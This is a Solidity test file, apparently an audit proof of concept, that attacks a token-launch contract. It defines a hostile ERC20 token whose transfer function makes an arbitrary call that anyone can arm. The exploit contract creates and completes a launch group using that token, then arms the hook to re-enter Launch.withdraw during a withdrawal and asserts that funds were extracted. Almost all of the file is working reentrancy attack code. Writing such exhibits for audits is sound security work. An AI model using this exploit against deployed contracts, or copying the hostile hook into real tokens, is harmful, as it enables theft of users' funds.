// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract HookToken_278_L07_r2 {
    string public name = "Hook";
    string public symbol = "HOOK";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public hookTarget;
    bytes public hookData;
    bool public hookEnabled;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        if (hookEnabled) {
            hookEnabled = false;
            (bool ok,) = hookTarget.call(hookData);
            ok;
        }
    }

    function setHook(address target, bytes calldata data) external {
        hookTarget = target;
        hookData = data;
        hookEnabled = true;
    }
}

contract Exploit_278_L07_r2 is ExhibitHarness {
    bytes32 constant HOOK_GROUP = keccak256("hookGroup");

    function exploit() internal override {
        _impact("token_decimals", 18);
        HookToken_278_L07_r2 hook = new HookToken_278_L07_r2();
        _createGroup(hook);
        _participate(hook);
        _completeGroup();
        _attacker(address(hook));
        _measureToken(address(hook));
        uint256 amount = 1000 * 10 ** 18;
        hook.setHook(address(launch), abi.encodeWithSelector(Launch.withdraw.selector, address(hook), amount));
        vm.prank(testWithdrawalAddress);
        launch.withdraw(address(hook), amount);
        assertGt(hook.balanceOf(address(hook)), 0, "no extraction");
    }

    function _createGroup(HookToken_278_L07_r2 hook) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** 18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** 18,
            minTokenAmountPerUser: 500 * 10 ** 18,
            maxTokenAmountPerUser: 3000 * 10 ** 18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(HOOK_GROUP, address(hook), cfg, settings);
    }

    function _participate(HookToken_278_L07_r2 hook) private {
        hook.mint(user1, 1000 * 10 ** 18);
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: HOOK_GROUP,
            launchParticipationId: keccak256("hookPart"),
            userId: keccak256("hookUser"),
            userAddress: user1,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(hook),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        hook.approve(address(launch), 1000 * 10 ** 18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(HOOK_GROUP, LaunchGroupStatus.COMPLETED);
    }
}
